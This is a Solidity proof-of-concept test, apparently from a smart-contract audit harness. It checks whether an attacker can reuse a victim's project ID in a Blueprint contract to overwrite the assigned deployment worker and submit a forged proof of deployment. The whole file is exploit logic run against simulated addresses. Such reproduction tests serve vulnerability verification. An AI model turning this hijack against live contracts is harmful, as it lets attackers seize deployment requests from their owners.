// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9003_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = makeAddr("victim");
        address victimWorker = makeAddr("victimWorker");
        bytes32 pid = keccak256("victim project");

        // Victim creates a private deployment request assigned to its own worker
        vm.startPrank(victim);
        bytes32 req = blueprint.createProjectIDAndPrivateDeploymentRequest(
            pid, "base64Proposal", victimWorker, "https://victim.crestal.network"
        );
        vm.stopPrank();

        (BlueprintCore.Status stBefore, address wBefore) = blueprint.requestDeploymentStatus(req);
        assertTrue(wBefore == victimWorker, "victim worker not assigned");
        assertTrue(stBefore == BlueprintCore.Status.Pickup, "victim request not Pickup");

        // Attacker attempts to collide/overwrite the victim requestID with its own worker
        address attacker = makeAddr("attacker");
        address attackerWorker = makeAddr("attackerWorker");
        _attacker(attacker);

        vm.startPrank(attacker);
        bool ok;
        try blueprint.createProjectIDAndPrivateDeploymentRequest(
            pid, "base64Proposal", attackerWorker, "https://victim.crestal.network"
        ) returns (bytes32) {
            ok = true;
        } catch {
            ok = false;
        }

        if (ok) {
            // Attacker now recorded as deployWorkerAddr -> can submit forged proof
            try blueprint.submitProofOfDeployment(pid, req, "forgedProof") {
                (BlueprintCore.Status stAfter, address wAfter) = blueprint.requestDeploymentStatus(req);
                assertTrue(wAfter == attackerWorker, "worker not hijacked");
                assertTrue(stAfter == BlueprintCore.Status.GeneratedProof, "proof not forged");
            } catch {}
        }
        vm.stopPrank();

        assertTrue(ok, "requestID collision/hijack not possible - claim does not reproduce");
    }
}
